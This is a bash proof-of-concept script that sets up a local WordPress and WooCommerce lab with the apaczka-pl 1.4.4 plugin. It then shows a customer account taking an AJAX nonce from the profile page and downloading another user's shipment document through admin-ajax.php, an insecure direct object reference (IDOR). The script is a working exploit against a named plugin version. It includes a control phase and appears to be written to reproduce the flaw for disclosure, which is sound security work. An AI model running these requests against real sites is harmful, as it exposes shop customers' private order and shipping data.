#!/usr/bin/env bash
set -euo pipefail

LAB="/tmp/wp-lab-customer"
SITE="http://127.0.0.1:7003"
PLUGIN_VERSION="1.4.4"
WC_VERSION="9.9.5"

mkdir -p "$LAB"
cd "$LAB"

echo "==> 1. Writing docker-compose.yml"
cat > docker-compose.yml <<'EOF'
services:
  db:
    image: mysql:8.0
    environment:
      MYSQL_ROOT_PASSWORD: root
      MYSQL_DATABASE: wordpress
      MYSQL_USER: wp
      MYSQL_PASSWORD: wp
    volumes:
      - db:/var/lib/mysql

  wordpress:
    image: wordpress:6.7-php8.2-apache
    depends_on:
      - db
    ports:
      - "127.0.0.1:7003:80"
    environment:
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: wp
      WORDPRESS_DB_PASSWORD: wp
      WORDPRESS_DB_NAME: wordpress

volumes:
  db:
EOF

echo "==> 2. Starting stack from clean state"
docker compose down -v
docker compose up -d

echo "==> 3. Waiting for database"
for i in $(seq 1 60); do
  if docker compose exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1; then
    break
  fi
  sleep 2
  if [ "$i" -eq 60 ]; then echo "database never came up"; exit 1; fi
done
sleep 5

echo "==> 4. Installing WP-CLI in the container"
docker compose exec -T wordpress bash -c 'curl -sO https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && mv wp-cli.phar /usr/local/bin/wp && chmod +x /usr/local/bin/wp' < /dev/null

echo "==> 5. Installing WordPress"
for i in 1 2 3 4 5; do
  if docker compose exec -T wordpress wp core install --url="$SITE" --title=Lab \
      --admin_user=admin --admin_password='AdminPass!2026' --admin_email=admin@lab.test \
      --skip-email --path=/var/www/html --allow-root < /dev/null; then
    break
  fi
  sleep 5
  if [ "$i" -eq 5 ]; then echo "core install failed"; exit 1; fi
done

echo "==> 6. Installing WooCommerce $WC_VERSION"
docker compose exec -T wordpress wp plugin install woocommerce --version="$WC_VERSION" --activate --path=/var/www/html --allow-root < /dev/null
docker compose exec -T wordpress wp plugin is-active woocommerce --path=/var/www/html --allow-root < /dev/null || { echo "woocommerce not active"; exit 1; }

echo "==> 7. Installing apaczka-pl $PLUGIN_VERSION"
docker compose exec -T wordpress wp plugin install apaczka-pl --version="$PLUGIN_VERSION" --activate --path=/var/www/html --allow-root < /dev/null
docker compose exec -T wordpress wp plugin is-active apaczka-pl --path=/var/www/html --allow-root < /dev/null || { echo "apaczka-pl not active"; exit 1; }

echo "==> 8. Creating customer account"
docker compose exec -T wordpress wp user create customer1 cust@lab.test \
  --role=customer --user_pass='CustPass!2026' --path=/var/www/html --allow-root < /dev/null

echo "==> 9. Creating victim order owned by admin with a courier shipment"
ORDER_ID=$(docker compose exec -T wordpress wp eval '
$o = wc_create_order( array( "customer_id" => 1 ) );
$o->set_billing_first_name( "Alice" );
$o->set_billing_last_name( "Admin-Customer" );
$o->set_billing_address_1( "12 Private Street" );
$o->set_billing_city( "Lagos" );
$o->save();
$r = new stdClass();
$r->order = new stdClass();
$r->order->id = 987654;
$o->update_meta_data( "_apaczka", array( "apaczka_response" => $r ) );
$o->save();
echo $o->get_id();
' --path=/var/www/html --allow-root < /dev/null | tail -n1 | tr -d '\r')
echo "victim order id: $ORDER_ID"

login() {
  local user="$1" pass="$2" jar="$3"
  rm -f "$jar"
  curl -s -c "$jar" -b "$jar" "$SITE/wp-login.php" -o /dev/null
  curl -s -c "$jar" -b "$jar" -o /dev/null \
    -d "log=$user&pwd=$pass&wp-submit=Log+In&redirect_to=/wp-admin/&testcookie=1" \
    "$SITE/wp-login.php"
  grep -q wordpress_logged_in "$jar" || { echo "login failed for $user"; exit 1; }
}

profile_check() {
  local jar="$1"
  local meta
  meta=$(curl -s -b "$jar" -o "$LAB/profile.html" -w "%{http_code} %{redirect_url}" "$SITE/wp-admin/profile.php")
  echo "profile.php: HTTP/redirect $meta" >&2
  grep -o "apaczka_ajax_nonce = '[^']*'" "$LAB/profile.html" | sed "s/.*= '//; s/'$//" || true
}

download() {
  local jar="$1" nonce="$2"
  curl -s -b "$jar" \
    -d "action=apaczka&apaczka_action=download_turn_in&order_id=$ORDER_ID&security=$nonce" \
    "$SITE/wp-admin/admin-ajax.php" \
  | python3 -c '
import sys, json
d = json.load(sys.stdin)
print("status:", d.get("status"))
print("base64 length:", len(d.get("base64") or ""))
'
}

echo "==> 10. PHASE A: WooCommerce default settings (control, expect no nonce)"
login customer1 'CustPass!2026' "$LAB/cust_default.txt"
NONCE_DEFAULT=$(profile_check "$LAB/cust_default.txt" | tail -n1)
if [ -n "$NONCE_DEFAULT" ]; then
  echo "WARNING: nonce visible under default settings; the default-config claim does not hold"
else
  echo "default settings: customer cannot read the nonce, as expected"
fi

echo "==> 11. Enabling WooCommerce's documented customer wp-admin access (lab mu-plugin)"
docker compose exec -T wordpress bash -c "mkdir -p /var/www/html/wp-content/mu-plugins; echo '<?php add_filter(\"woocommerce_prevent_admin_access\", \"__return_false\"); add_filter(\"woocommerce_disable_admin_bar\", \"__return_false\");' > /var/www/html/wp-content/mu-plugins/lab-customer-admin.php" < /dev/null
docker compose exec -T wordpress cat /var/www/html/wp-content/mu-plugins/lab-customer-admin.php < /dev/null

echo "==> 12. PHASE B: customer reads apaczka nonce from profile page"
login customer1 'CustPass!2026' "$LAB/cust.txt"
NONCE=$(profile_check "$LAB/cust.txt" | tail -n1)
[ -n "$NONCE" ] || { echo "nonce not found for customer under documented setting"; exit 1; }
echo "nonce: $NONCE"

echo "==> 13. Customer downloads the admin's courier document (IDOR)"
RESULT=$(download "$LAB/cust.txt" "$NONCE")
echo "$RESULT"
echo "$RESULT" | grep -q "status: ok" || { echo "download did not return ok"; exit 1; }
echo "RESULT: customer-level account retrieved a shipment document for an order it does not own (WooCommerce documented wp-admin setting enabled)"
